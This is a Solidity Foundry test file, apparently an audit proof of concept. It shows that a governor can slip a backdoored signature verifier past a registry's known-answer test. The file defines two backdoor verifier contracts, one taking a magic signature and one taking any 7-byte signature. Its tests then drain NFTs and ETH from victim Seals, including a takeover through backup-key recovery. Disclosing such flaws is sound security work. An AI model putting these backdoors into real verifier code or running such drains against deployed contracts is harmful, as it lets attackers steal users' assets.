// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

// PoC: governor-backdoor-verifier-passes-kat
//
// The registry's known-answer test (KAT) checks a verifier on exactly three inputs: the stored
// valid triple, the same triple with message byte 0 flipped, and with signature byte 1 flipped.
// A verifier that wraps the real one and also accepts one "magic" signature agrees with the real
// verifier on all three, so it passes at propose() and again at activate(). Every Seal reads the
// one global registry on every call, so 30 days later the magic signature opens every Seal whose
// Falcon public key is known (and it always is: createSeal and every execute put it in calldata).
//
// Run (imports are root-relative, so this compiles from test/poc/ or from audit/pocs/ copied
// into test/):
//     forge test --match-path test/poc/governor-backdoor-verifier-passes-kat.t.sol -vv

import {Base} from "test/Base.t.sol";
import {Seal} from "src/seal/Seal.sol";
import {VerifierRegistry} from "src/seal/VerifierRegistry.sol";
import {IPQVerifier} from "src/interfaces/IPQVerifier.sol";
import {QuantumBoys} from "src/QuantumBoys.sol";

/// What a malicious governor would ship: honest on every input except one magic signature.
contract BackdoorVerifier is IPQVerifier {
    IPQVerifier public immutable inner;
    bytes32 public immutable magicHash;

    constructor(IPQVerifier inner_, bytes memory magic) {
        inner = inner_;
        magicHash = keccak256(magic);
    }

    function verify(bytes calldata publicKey, bytes calldata message, bytes calldata signature)
        external
        view
        returns (bool)
    {
        if (keccak256(signature) == magicHash) return true;
        return inner.verify(publicKey, message, signature);
    }
}

/// Another shape: accepts any 7-byte signature. The KAT's flipped signature keeps the KAT's own
/// length, so the KAT never probes this.
contract LengthBackdoorVerifier is IPQVerifier {
    IPQVerifier public immutable inner;

    constructor(IPQVerifier inner_) {
        inner = inner_;
    }

    function verify(bytes calldata publicKey, bytes calldata message, bytes calldata signature)
        external
        view
        returns (bool)
    {
        if (signature.length == 7) return true;
        return inner.verify(publicKey, message, signature);
    }
}

contract GovernorBackdoorVerifierPassesKatPoC is Base {
    Seal council; // the governor, a Seal, as the docs require
    bytes councilPk = bytes("council falcon");
    address attacker = makeAddr("attacker");
    bytes constant MAGIC = "open sesame";

    function setUp() public override {
        super.setUp();
        council = _sealFor(councilPk, bytes("council backup"));
        registry.setGovernor(address(council));
    }

    // ------------------------------------------------------------ helpers

    /// The governor Seal proposes `next` for `alg` through a Falcon-signed execute.
    function _govPropose(uint8 alg, address next) internal {
        VerifierRegistry.KnownAnswer memory none; // ignored for an existing alg: the stored KAT is used
        _exec(
            council, councilPk, _call(address(registry), 0, abi.encodeCall(VerifierRegistry.propose, (alg, next, none))), 0
        );
        (address pendingNext,) = registry.pending(alg);
        assertEq(pendingNext, next, "backdoor passed the KAT at propose()");
    }

    /// Waits out the timelock; anyone (here the attacker) activates, and the KAT runs again.
    function _activateAfterTimelock(uint8 alg, address expected) internal {
        vm.warp(vm.getBlockTimestamp() + registry.TIMELOCK());
        vm.prank(attacker);
        registry.activate(alg);
        assertEq(registry.verifierOf(alg), expected, "backdoor passed the KAT again at activate()");
    }

    /// Everything a Seal holds: the given Boys and all its ETH, to the attacker.
    function _drainCalls(Seal s, uint256[] memory ids) internal view returns (Seal.Call[] memory c) {
        c = new Seal.Call[](ids.length + 1);
        for (uint256 i; i < ids.length; ++i) {
            c[i] = Seal.Call(address(boys), 0, abi.encodeCall(boys.transferFrom, (address(s), attacker, ids[i])));
        }
        c[ids.length] = Seal.Call(attacker, address(s).balance, "");
    }

    function _ids(uint256 a, uint256 b) internal pure returns (uint256[] memory r) {
        r = new uint256[](2);
        r[0] = a;
        r[1] = b;
    }

    function _id(uint256 a) internal pure returns (uint256[] memory r) {
        r = new uint256[](1);
        r[0] = a;
    }

    // ------------------------------------------------------------ the claim

    /// Main path: a magic-signature backdoor passes the KAT twice, then empties a Seal with no
    /// Falcon signature at all.
    function test_backdoorPassesKat_thenStealsSealedBoysAndEth() public {
        Seal s = _aliceSeal();
        _mint(address(s), 2); // Boys 1 and 2, minted straight into Alice's Seal
        vm.deal(address(s), 5 ether);
        assertTrue(boys.isSealed(1) && boys.isSealed(2));

        BackdoorVerifier bd = new BackdoorVerifier(IPQVerifier(address(falcon)), MAGIC);
        // It is indistinguishable from the real verifier on the KAT and on ordinary signatures.
        VerifierRegistry.KnownAnswer memory kat = registry.knownAnswer(FALCON);
        assertTrue(bd.verify(kat.publicKey, kat.message, kat.signature));
        assertFalse(bd.verify(alicePk, "anything", "garbage signature"));

        _govPropose(FALCON, address(bd));

        // Before activation the magic signature does nothing.
        Seal.Call[] memory calls = _drainCalls(s, _ids(1, 2));
        vm.prank(attacker);
        vm.expectRevert(Seal.BadSignature.selector);
        s.execute(calls, type(uint256).max, 0, alicePk, MAGIC);

        _activateAfterTimelock(FALCON, address(bd));

        // alicePk is public: it is in the calldata of Alice's createSeal and of every execute.
        calls = _drainCalls(s, _ids(1, 2));
        vm.prank(attacker);
        s.execute(calls, type(uint256).max, 0, alicePk, MAGIC);

        assertEq(boys.ownerOf(1), attacker);
        assertEq(boys.ownerOf(2), attacker);
        assertEq(attacker.balance, 5 ether);
        assertEq(address(s).balance, 0);
        assertFalse(boys.isSealed(1));
    }

    /// The other shape from the claim: "any 7-byte signature" also passes the KAT.
    function test_lengthBackdoorAlsoPassesKat() public {
        Seal s = _aliceSeal();
        _mint(address(s), 1);

        LengthBackdoorVerifier bd = new LengthBackdoorVerifier(IPQVerifier(address(falcon)));
        _govPropose(FALCON, address(bd));
        _activateAfterTimelock(FALCON, address(bd));

        Seal.Call[] memory calls = _drainCalls(s, _id(1));
        vm.prank(attacker);
        s.execute(calls, type(uint256).max, 0, alicePk, hex"00000000000000");
        assertEq(boys.ownerOf(1), attacker);
    }

    /// A holder who sees VerifierProposed and moves to a brand-new Seal during the 30 days is still
    /// robbed, because every Seal shares the registry. Only leaving the Seal system (an ECDSA
    /// address) escapes, and that gives up the post-quantum protection.
    function test_exitToFreshSealDuringTimelock_stillStolen_onlyEcdsaEscapes() public {
        Seal s = _aliceSeal();
        _mint(address(s), 2);

        BackdoorVerifier bd = new BackdoorVerifier(IPQVerifier(address(falcon)), MAGIC);
        _govPropose(FALCON, address(bd));

        // Day 1 of the timelock: Alice reacts. Boy 1 goes to a fresh Seal with brand-new keys,
        // Boy 2 goes to her plain ECDSA address.
        bytes memory freshPk = bytes("alice fresh falcon key");
        Seal fresh = _sealFor(freshPk, bytes("alice fresh backup"));
        _exec(s, alicePk, _call(address(boys), 0, abi.encodeCall(boys.transferFrom, (address(s), address(fresh), 1))), 0);
        _exec(s, alicePk, _call(address(boys), 0, abi.encodeCall(boys.transferFrom, (address(s), alice, 2))), 0);
        assertTrue(boys.isSealed(1));
        assertFalse(boys.isSealed(2));

        _activateAfterTimelock(FALCON, address(bd));

        // freshPk is public from the fresh Seal's createSeal calldata.
        Seal.Call[] memory calls = _drainCalls(fresh, _id(1));
        vm.prank(attacker);
        fresh.execute(calls, type(uint256).max, 0, freshPk, MAGIC);

        assertEq(boys.ownerOf(1), attacker, "the fresh Seal did not help");
        assertEq(boys.ownerOf(2), alice, "only the unsealed (ECDSA) Boy escaped");
    }

    /// Variant on the backup scheme (alg 2). This needs the victim's backup PUBLIC key, which is
    /// stored only as a hash and appears on chain only when that key is used (startRecovery).
    /// So it works only against Seals whose backup key was revealed, and only if the owner does
    /// not react within 7 days. Shown here: the attack against a revealed backup key, and the
    /// two limits that cap it.
    function test_backupAlgBackdoor_recoveryTakeover_onlyIfBackupKeyRevealed() public {
        Seal s = _aliceSeal();
        _mint(address(s), 1);

        // Earlier, Alice used her backup key once (e.g. a recovery she later cancelled), which put
        // aliceBackupPk in calldata.
        bytes32 d = s.recoveryDigest(keccak256("alice replacement"), s.recoveryNonce());
        s.startRecovery(keccak256("alice replacement"), aliceBackupPk, slh.sign(aliceBackupPk, abi.encodePacked(d)));
        _exec(s, alicePk, _call(address(s), 0, abi.encodeCall(Seal.cancelRecovery, ())), 0);

        // Bob's Seal never used its backup key, so its backup public key is unknown.
        Seal bobSeal = _sealFor(bytes("bob falcon"), bytes("bob secret backup"));

        BackdoorVerifier bd = new BackdoorVerifier(IPQVerifier(address(slh)), MAGIC);
        _govPropose(SLH, address(bd));
        _activateAfterTimelock(SLH, address(bd));

        bytes memory attackerPk = bytes("attacker falcon key");

        // Limit 1: without the backup public key, the hash check stops the attacker.
        vm.expectRevert(Seal.WrongKey.selector);
        bobSeal.startRecovery(keccak256(attackerPk), bytes("a guess"), MAGIC);

        // Against the revealed key: recovery to the attacker's key with the magic signature.
        vm.prank(attacker);
        s.startRecovery(keccak256(attackerPk), aliceBackupPk, MAGIC);
        assertEq(s.pendingKeyHash(), keccak256(attackerPk));

        // Alice does not react within 7 days (Limit 2: one setBackup to a fresh, unrevealed backup
        // key would cancel this and lock the attacker out for good; see test_recovery_replacingTheBackupCancels).
        vm.warp(vm.getBlockTimestamp() + 7 days);
        bytes memory pop = _possession(s, attackerPk);
        vm.prank(attacker);
        s.finishRecovery(attackerPk, pop);
        assertEq(s.keyHash(), keccak256(attackerPk));

        _exec(s, attackerPk, _drainCalls(s, _id(1)), 0);
        assertEq(boys.ownerOf(1), attacker);
    }
}
